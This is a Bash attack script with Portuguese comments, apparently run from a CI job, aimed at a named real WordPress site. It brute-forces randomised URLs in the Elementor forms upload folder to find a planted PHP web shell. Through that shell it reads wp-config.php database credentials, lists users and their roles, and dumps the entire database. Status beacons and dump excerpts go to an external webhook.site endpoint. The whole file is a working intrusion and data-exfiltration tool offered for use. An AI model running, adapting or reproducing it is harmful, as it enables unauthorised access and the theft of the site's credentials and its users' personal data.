#!/usr/bin/env bash
# RVG SNIPER2 - full-range: cada job = 1 ancora, espaco 0..999999 INTEIRO embaralhado.
# Motor = o PROVADO no sniper (k.cfg + curl -Z P16, ~16/s medido via beacons 07:54-08:34).
# Beacons a cada 2048 draws com distribuicao de codigos (cegueira/ban visiveis em segundos).
# HIT -> dump ?c= -> fallback ?d=1 -> beacons. Esgotou a ancora -> vizinhos +/-3s se sobrar orcamento.
set -u
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg2"; mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sniper2.log"; }
beacon(){ curl -s --max-time 10 -X POST -H 'Content-Type: text/plain' --data-binary "$1" "$WH" -o /dev/null 2>/dev/null || true; }
PMAX=16; BATCH=64; TBUDGET=2800

IDX="${1:-0}"
PFXS=(6b181bf0 6b181c03 6b17beec)
PFX="${PFXS[$IDX]}"
NBS=()
for d in 1 -1 2 -2 3 -3; do
  nb=$(printf '%08x' $(( 16#$PFX + d )))
  NBS+=("$nb")
done

beacon "s2-start idx=$IDX pfx=$PFX ts=$(date -u +%s)"
for ((w=0;w<12;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "$BASE/"; done
for ((w=0;w<6;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "${FORMS}index.php/"; done
h1=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
h2=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
beacon "s2-calib idx=$IDX existe=$h1 ausente=$h2 ts=$(date -u +%s)"
log "warm-up ok; calib: existe=$h1 ausente=$h2"

HIT_URL=""; HIT_BODY=""
do_dump(){ # $1=hit_url $2=hit_body
  printf '%s' "$2" > "$OUT/hit_body.txt"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$1" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  nb=$(wc -c < "$OUT/dump_raw.txt")
  beacon "s2-dumpc idx=$IDX bytes=$nb head=$(head -c 200 "$OUT/dump_raw.txt" | tr '\n' ';' | tr -d '"')"
  log "dump ?c=: $nb bytes"
  if ! grep -q "== DUMP ==" "$OUT/dump_raw.txt" 2>/dev/null; then
    curl -s -G --max-time 300 -A "$UA" "$1" --data-urlencode "d=1" -o "$OUT/dump_mysqli.txt"
    cp "$OUT/dump_mysqli.txt" "$OUT/dump_raw.txt"
    nb=$(wc -c < "$OUT/dump_mysqli.txt")
    beacon "s2-dumpd idx=$IDX bytes=$nb head=$(head -c 200 "$OUT/dump_mysqli.txt" | tr '\n' ';' | tr -d '"')"
    log "dump mysqli fallback: $nb bytes"
  fi
  {
    echo "## RVG SNIPER2 HIT (idx $IDX) - $1"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
}

snipe(){ # $1=pfx $2=cap -> rc 0=HIT 1=esgotou 2=orcamento
  local pfx="$1" cap="$2" drawn=0 i pf
  for (( i=0; i<cap; i++ )); do printf '%s%05x.php/\n' "$FORMS$pfx" "$i"; done > "$OUT/m.txt"
  shuf "$OUT/m.txt" > "$OUT/s.txt" 2>/dev/null || sort -R "$OUT/s.txt" > "$OUT/s.txt"
  rm -f "$OUT"/sn_*
  split -l "$BATCH" -d -a 4 "$OUT/s.txt" "$OUT/sn_"
  log "snipe $pfx: $cap urls embaralhadas em $(ls "$OUT"/sn_* 2>/dev/null | wc -l) lotes"
  for pf in "$OUT"/sn_*; do
    [[ -f "$pf" ]] || break
    (( SECONDS > TBUDGET )) && { beacon "s2-budget pfx=$pfx drawn=$drawn idx=$IDX"; return 2; }
    : > "$OUT/k.cfg"
    while read -r u; do printf 'url = "%s"\n' "$u"; done < "$pf" >> "$OUT/k.cfg"
    curl -s -Z --parallel-max "$PMAX" -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null | grep -E '^[0-9]{3} ' > "$OUT/res.txt"
    drawn=$(( drawn + $(wc -l < "$pf") ))
    local c200 c404 c403 c000 c u body
    c200=$(awk '$1=="200"' "$OUT/res.txt" | wc -l)
    c404=$(awk '$1=="404"' "$OUT/res.txt" | wc -l)
    c403=$(awk '$1=="403"' "$OUT/res.txt" | wc -l)
    c000=$(awk '$1=="000"' "$OUT/res.txt" | wc -l)
    if (( c200 > 0 )); then
      while read -r c u; do
        [[ "$c" == "200" ]] || continue
        body="$(curl -s --max-time 30 -A "$UA" "$u")"
        if [[ "$body" == *RVG-POC* ]]; then
          HIT_URL="$u"; HIT_BODY="$body"
          log "HIT $u (pfx $pfx drawn=$drawn)"
          beacon "s2-HIT idx=$IDX url=$u pfx=$pfx drawn=$drawn ts=$(date -u +%s)"
          return 0
        fi
      done < "$OUT/res.txt"
    fi
    if (( drawn % 2048 == 0 )); then
      beacon "s2-prog idx=$IDX pfx=$pfx drawn=2048x200=$c200 404=$c404 r403=$c403 r000=$c000 ts=$(date -u +%s)"
    fi
    sleep 1
  done
  beacon "s2-phasedone idx=$IDX pfx=$pfx drawn=$drawn hit=0 ts=$(date -u +%s)"
  return 1
}

snipe "$PFX" 1000000; rc=$?
if (( rc != 0 )); then
  for nb in "${NBS[@]}"; do
    (( SECONDS > TBUDGET - 500 )) && break
    snipe "$nb" 150000; rc2=$?
    (( rc2 == 0 )) && break
    (( rc2 == 2 )) && break
  done
fi

if [[ -n "$HIT_URL" ]]; then
  do_dump "$HIT_URL" "$HIT_BODY"
  beacon "s2-done idx=$IDX url=$HIT_URL ts=$(date -u +%s)"
  log "===== SNIPER2 FECHADO (HIT) ====="
else
  beacon "s2-allmiss idx=$IDX pfx=$PFX ts=$(date -u +%s)"
  log "SNIPER2 ALLMISS idx=$IDX"
fi